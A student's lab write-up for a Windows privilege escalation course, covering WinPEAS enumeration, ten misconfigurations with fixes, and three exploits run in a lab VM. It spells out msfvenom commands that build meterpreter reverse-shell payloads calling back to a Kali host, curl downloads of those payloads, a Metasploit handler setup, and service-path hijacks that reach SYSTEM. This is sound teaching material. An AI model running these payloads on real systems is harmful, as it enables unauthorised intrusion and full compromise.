## [Module 2](https://github.com/sophialevasseur/SEC-335/wiki/Module-2)

# Instructions
### Learning Objectives
* After completing this assignment, you will be able to:
   1. Run WinPEAS to enumerate a Windows 10 system for misconfigurations
   2. Interpret WinPEAS output to identify privilege escalation vectors
   3. Analyze common Windows privilege escalation paths
   4. Understand remediation strategies for identified vulnerabilities
   5. Exploit local privilege escalation vulnerabilities

### Background
* WinPEAS (Windows Privilege Escalation Awesome Scripts) is an open-source auditing tool that automates the process of identifying privilege escalation paths on Windows systems. It checks for:
   * Kernel vulnerabilities
   * Misconfigured services
   * Unquoted service paths
   * Insecure file/folder permissions
   * Stored credentials
   * AlwaysInstallElevated registry settings
   * Scheduled tasks
   * Insecure GUI applications
   * And more

### Lab Environment Setup
*** Use your Windows 10 VM on Proxmox ***

* Run these commands as Administrator on your Windows 10 VM from the command prompt. 
* You’ll be working extensively within the command prompt in this class.

***
<img width="475" height="232" alt="image" src="https://github.com/user-attachments/assets/6eaf288a-408a-4697-a7dc-a2e3d1c24208" />

***

# Task 1: WinPEAS Enumeration 
* **Objective**: Download, verify, and execute WinPEAS on the target system.

***
<img width="473" height="57" alt="image" src="https://github.com/user-attachments/assets/4ef11356-1c11-4646-8d45-aa725836ab4b" />

***

### Steps:

1. Download the WinPEAS PowerShell script from the official GitHub repository
2. Open an non-elevated Powershell prompt which is your “champuser” account
3. Change to the directory of the WinPeas Powershell script file.
4. Verify the file hash before execution
5. Set the PowerShell execution policy so it bypasses the Current User. Do not enable global “Unrestricted” policies. Using “Bypass” is a technique used by threat actors to run scripts quickly.
6. Perform the step above before running the script below.
7. Run WinPEAS and capture the output

***
<img width="785" height="370" alt="image" src="https://github.com/user-attachments/assets/0fe10478-ad5d-4120-9035-cca5d7399ba9" />

***

### Task 1 Deliverables: 
***
<img width="475" height="200" alt="image" src="https://github.com/user-attachments/assets/a872806c-58ac-4b96-9640-1c32abd8e99d" />

***

* Screenshot of WinPEAS banner and initial execution
***
<img width="432" height="326" alt="image" src="https://github.com/user-attachments/assets/8619f7d5-15a4-48b6-8fc9-19e6e0c6c062" />

***

* Screenshot of the color-coded output summary
***
<img width="725" height="154" alt="image" src="https://github.com/user-attachments/assets/c32ee36a-6711-4036-be79-fff4e625e76f" />

***

* Output file saved as winpeas_output_[yourname].txt
***
<img width="562" height="307" alt="image" src="https://github.com/user-attachments/assets/c74114a9-2b5a-4aa9-9170-cae5515c029e" />

***

# Task 2: *Setup Vulnerable VM* 

* *Objective*: Setup insecure settings on Windows 10 VM that allow local privilege escalation.

1. Download the winlocalpriv_escalation.zip file from Canvas. Password for the archive is: password. 

2. Unzip the file and open an elevated Powershell prompt, change to the directory of the unzipped file.
Run:
   * `.\Setup-Lab.ps1 -BenignServicePath “./benign-service/benign-service.exe” -ExploitPayloadPath "exploit-payload/exploit-payload.exe" -LabUser "champuser"`

*** 
<img width="455" height="260" alt="image" src="https://github.com/user-attachments/assets/c3db2ee3-383d-4076-bb7a-d41c727c6fc4" />

***
## Tech Journal Questions: 
* Document the bypass method.
   * I ended up giving the bypass method to CurrentUser for ease. 

### Document the 10 vulnerabilities to explain how it elevates privileges. This should explain what specific weakness is being exploited.
1. [Unquoted Service Path - VulnSvc](https://medium.com/@SumitVerma101/windows-privilege-escalation-part-1-unquoted-service-path-c7a011a8d8ae)
* Occurs when a Windows service path contains spaces and lacks enclosing quotation marks.
* Write a short summary on how to exploit each vulnerability.
   * If an attacker has permissions to an earlier parent file and adds a .exe, windows will execute it with elevated permissions upon service startup. 
* Write a short summary on how to fix each vulnerability.
  * To fix you can either always put commands in quotation marks or change permissions to only elevated users can write and modify root folders/directories.

***

2. [AlwaysInstallElevated - HKLM + HKCU](https://learn.microsoft.com/en-us/windows/win32/msi/alwaysinstallelevated)
* A Windows policy that forces the Windows Installer (msiexec) to run any .msi package with highest-level SYSTEM privileges, even when launched by a standard, unprivileged user.
* Write a short summary on how to exploit each vulnerability.
   * To install a package with elevated privileges, set the AlwaysInstallElevated value to 1 under both of the following registry keys:
> HKEY_CURRENT_USER\Software\Policies\Microsoft\Windows\Installer

> HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\Installer

* Write a short summary on how to fix each vulnerability.
   * You can either set both keys to 0, remove them completely, or create a group policy to disable the always install with elevated priviledges to disabled. 

***

3. [Weak Service Permissions - WeakSvc](https://www.ired.team/offensive-security/privilege-escalation/weak-service-permissions)
* A low privileged user is allowed to change service configuration and overwrite the binary the service launches when it starts.
* Write a short summary on how to exploit each vulnerability.
   * You can use sc config <service> binpath= "<malicious path>" to point the service at an attacker-controlled executable, then restart the service so it runs the malicious binary with the service's privileges.
* Write a short summary on how to fix each vulnerability.
   * Restrict the service's security descriptor so only Administrators or system have service/change/config rights, following least-privilege for service ACLs.
* [Additional Resource](https://github.com/nickvourd/Windows-Local-Privilege-Escalation-Cookbook/blob/master/Notes/WeakServicePermissions.md)

***

4. [Weak Registry Permissions - RegSvc](https://github.com/nickvourd/Windows-Local-Privilege-Escalation-Cookbook/blob/master/Notes/WeakRegistryPermissions.md#exploitation)
* Allows an unprivileged user to escalate privileges to _NT AUTHORITY\SYSTEM_ by modifying the service's ImagePath registry key to point to a malicious binary.
* Write a short summary on how to exploit each vulnerability.
   * An attacker can modify the ImagePath value to point to a malicious executable, then restart or wait for the service to launch it, achieving privilege escalation.
* Write a short summary on how to fix each vulnerability.
   * Adjust permissions on registry hives initiated through this mechanism

***

5. [DLL Hijacking - DLLHijackSvc](https://securityscorecard.com/blog/what-is-dll-hijacking-understanding-and-preventing-the-threat/)
* Occurs when an application searches for a required Dynamic Link Library (DLL) in an insecure directory, allowing an attacker to place a malicious DLL in that path and execute code.
* Write a short summary on how to exploit each vulnerability.
   * Exploit by tricking a legitimate Windows application into loading a malicious DLL instead of the intended one.
* Write a short summary on how to fix each vulnerability.
   * Secure the DLL Search Order and restrict File System Permissions

***

6. [Missing Service Binary - MissingBinSvc](https://www.ired.team/offensive-security/privilege-escalation/unquoted-service-paths)
* Write a short summary on how to exploit each vulnerability.
   * When a service's binary path contains spaces and isn't wrapped in quotes, so a low-privileged user with write access to one of those parent directories can drop a malicious executable named to match one of those segments and have it run with the service's privileges when the service starts.
* Write a short summary on how to fix each vulnerability.
   *  Wrap the service's binary path in quotation marks.


***

7. [Writable PATH Directory](https://attack.mitre.org/techniques/T1574/007/) 
* Write a short summary on how to exploit each vulnerability.
   *  If a directory listed in the system or user PATH environment variable is writable by a low-privileged user, an attacker can place a malicious executable or DLL with the same name as one a privileged process/service will load, so that when that process runs, it loads the attacker's file instead of the legitimate one, running with elevated privileges.
* Write a short summary on how to fix each vulnerability.
   *  Ensure all directories in the PATH are writable only by Administrators/SYSTEM, remove unnecessary or non-existent entries from PATH, and have applications load DLLs using fully-qualified paths rather than relying on search order.

***

8. [Startup Folder Permissions](https://attack.mitre.org/techniques/T1547/001/)
* Write a short summary on how to exploit each vulnerability.
   *  If a low-privileged user has write access to a Startup folder that runs on another user's logon, such as the All Users Startup folder (C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp) — they can drop a malicious executable or shortcut there so it automatically executes with that user's privileges the next time they log in.

* Write a short summary on how to fix each vulnerability.
   *  Restrict write access to Startup folders (especially the all-users/common Startup folder) to Administrators/SYSTEM only, and periodically audit their contents for unauthorized entries.


***

9. [Unattend.xml with Credentials](https://github.com/nickvourd/Windows-Local-Privilege-Escalation-Cookbook/blob/master/Notes/AnswerFiles.md)
* Write a short summary on how to exploit each vulnerability.
   *  Exploit Unattended files by reading their contents to obtain encoded passwords and gain unauthorized access to privileged accounts or sensitive resources.

* Write a short summary on how to fix each vulnerability.
   *  Ensure that password fields utilize strong encryption formats, or consider removing them if they are not necessary for the use of these files.


***

10. [Scheduled Task - VulnScheduledTask](https://attack.mitre.org/techniques/T1053/005/)
* Write a short summary on how to exploit each vulnerability.
   *  Attackers can use the netapi32 library and Windows Management Instrumentation (WMI) to create a scheduled task

* Write a short summary on how to fix each vulnerability.
   *  Ensure scheduled task binaries and their containing directories are writable only by Administrators/SYSTEM, restrict who can create/modify/delete scheduled tasks, and regularly audit existing tasks for unauthorized or unexpected entries.



# Task 3: *SKIP TASK*

# Task 4: Exploitation
## Objective: 

> Create a payload with msfvenom, start a Metasploit listener, and Elevate ‘champuser’ to the SYSTEM context

### Kali VM: 
* In a terminal execute the two commands below, where LHOST = Kali IP and LPORT = The port you want to listen on: 
   * `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.17.49 LPORT=4444 -f exe > svchost64.exe`
   * `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.17.49 LPORT=4444 -f msi > elevate.msi`

***
<img width="455" height="91" alt="image" src="https://github.com/user-attachments/assets/ff301bcc-fb90-4482-8966-aeade1e8b885" />

***
<img width="460" height="65" alt="image" src="https://github.com/user-attachments/assets/55ca5bf6-a428-4a72-979d-2832bca86ec8" />

***


* Set up another connection on a kali port with the following command: 
   * `python3 -m http.server 8000`

### Windows VM: 
* On your windows vm curl the executable you just created on Kali
   * `curl.exe http://10.0.17.49:8000/svchost64.exe -o svchost64.exe`
   * `curl.exe http://10.0.17.49:8000/elevate.msi -o elevate.msi`

***
<img width="475" height="154" alt="image" src="https://github.com/user-attachments/assets/9ac75896-d62d-4bb8-a12d-3566cb1c87ce" />

***

### Kali VM: 
* Open the msfconsole with the following command: 
   * `msfconsole -q`

***
<img width="326" height="57" alt="image" src="https://github.com/user-attachments/assets/890fd29a-ecb9-4ee7-890a-116177627b09" />

***

* Input this into the console
   * `jobs -K`
   * `use exploit/multi/handler`
   * `set payload windows/x64/meterpreter/reverse_tcp`
   * `set LHOST <IP>`
   * `set LPORT <PORT>`
   * `set ExitOnSession false`
   * `exploit -j`

***
<img width="330" height="236" alt="image" src="https://github.com/user-attachments/assets/c833e786-3509-4db8-ab8d-aa8f0fbcf911" />

***

* To confirm that it is running on the background of windows: 
   * `jobs`

***
<img width="450" height="191" alt="image" src="https://github.com/user-attachments/assets/97bad473-0636-4cf5-b740-e9d71ef25424" />

***

# Task 5: Exploit vulnerabilities
* *Objective*: Exploit vulnerabilities.
   * Exploit 3 of the 10 vulnerabilities to obtain SYSTEM level privileges using the ‘champuser’ account. Use the resources found from Task #3.

## Vulnerability 1: AlwaysInstallElevated
* Ensure that registry keys are set on Windows: 
   * `Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\Installer" -Name AlwaysInstallElevated`
   * `Get-ItemProperty "HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer" -Name AlwaysInstallElevated`

* **KALI MACHINE**: start rat and listening port up
   * `python3 -m http.server 8000`

***
<img width="460" height="80" alt="image" src="https://github.com/user-attachments/assets/a6f984f0-833e-46f8-a33d-073b80504ed0" />

***

* **WINDOWS MACHINE**: Curl the elevate.msi package to your windows machine and execute
   * `curl "http://10.0.17.49:8000/elevate.msi -o elevate.msi`
   * `.\elevate.msi`
***
<img width="476" height="32" alt="image" src="https://github.com/user-attachments/assets/411ccb73-f08a-4aa5-a8e5-e999303ac63a" />

***

* **KALI MACHINE**: Review your jobs and sessions on the MSF: 
   * type enter to write your command. 
   * `jobs` will show you your current vulnerabilities. 
***
<img width="362" height="131" alt="image" src="https://github.com/user-attachments/assets/5423f52d-4c11-4259-b963-0fb3774b603d" />

***
   * `sessions` will show your active sessions
   * We know that it worked because under information we are running with SYSTEM priviledges.

***
<img width="644" height="127" alt="image" src="https://github.com/user-attachments/assets/68aa17a0-d802-4207-8032-35f14b718fa9" />

***

## Vulnerability 2: Vulnerable.exe
* **KALI MACHINE**: Create your vulnerable.exe file and start up your server again. 
   * `msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.17.49 LPORT=4444 -f exe-service > Vulnerable.exe`
   * `python3 -m http.server 8000`


***
<img width="698" height="101" alt="image" src="https://github.com/user-attachments/assets/a9074ed8-5613-4821-b586-81ca41cf24bf" />

***
<img width="469" height="110" alt="image" src="https://github.com/user-attachments/assets/40a8c402-185c-47e1-902f-c8094d14d345" />

***

* **WINDOWS MACHINE**: CD to your vulnerable service folder and curl vulnerable.exe into that folder
   * `cd "C:\Program Files\Vulnerable Service"`
   * `curl "http://10.0.17.49:8000/Vulnerable.exe -o Vulnerable.exe`
   * Check that it is there with `dir`
   * Open Windows Services and scroll to Vulnerable Service, right click, and select start


***
<img width="601" height="158" alt="image" src="https://github.com/user-attachments/assets/7a174658-d513-4f2b-abc6-1f9f305e106d" />

***
<img width="676" height="498" alt="image" src="https://github.com/user-attachments/assets/c311c35d-02df-4bcb-92b7-98d494362912" />

***

* **KALI MACHINE**: 
   * Check `jobs` and `sessions` to see if it worked.

***
<img width="637" height="311" alt="image" src="https://github.com/user-attachments/assets/afc45b34-d88f-43b5-b23c-164517b2a7ea" />

***

## Vulnerability 3: missing.exe
* **WINDOWS MACHINE**: cd to your missing folder, curl vulnerable.exe into the folder, change the name to missing.exe
   * `cd "C:\Program Files\Missing App"`
   * `curl "http://10.0.17.49:8000/Vulnerable.exe -o Vulnerable.exe`
   * `mv .\Vulnerable.exe .\missing.exe`
   * `dir`

***
<img width="553" height="310" alt="image" src="https://github.com/user-attachments/assets/756b6227-cdbd-4114-b0e1-ad1af6adafef" />

***

* **KALI MACHINE**: Start your server up
   * `python3 -m http.server 8000`


* **WINDOWS MACHINE**: Go back to Windows Services and start up missing service
  
***
<img width="582" height="328" alt="image" src="https://github.com/user-attachments/assets/24cd9929-ae34-4eb9-9821-b9d9bde5bd23" />

***

* **KALI MACHINE**: Check Sessions and Jobs: 
***
<img width="647" height="364" alt="image" src="https://github.com/user-attachments/assets/8725d23f-d59b-4df0-9a78-d764ecb3fdd2" />

***

* Lab Clean-up
   * On your windows VM cd to the folder with your Clean-Lab executable and run it: 

***

<img width="566" height="129" alt="image" src="https://github.com/user-attachments/assets/053ce4b2-f1d8-42b4-aaf2-63a6428f8ce1" />

***
<img width="486" height="191" alt="image" src="https://github.com/user-attachments/assets/034d4882-fd18-44b2-87ce-705d9cb42938" />

***



# Reflection: 
1. What did you like the most about this assignment?
   * I really enjoyed doing the exploits once I got the hang of things. It is so horrifying how easy it was to exploit once I understood how. 
2. What did you like the least about this assignment?
   * I felt as though the instructions were a little bit unclear in places, and there was a lot of different moving parts happening. This left me a little bit confused and unsure where to move on. 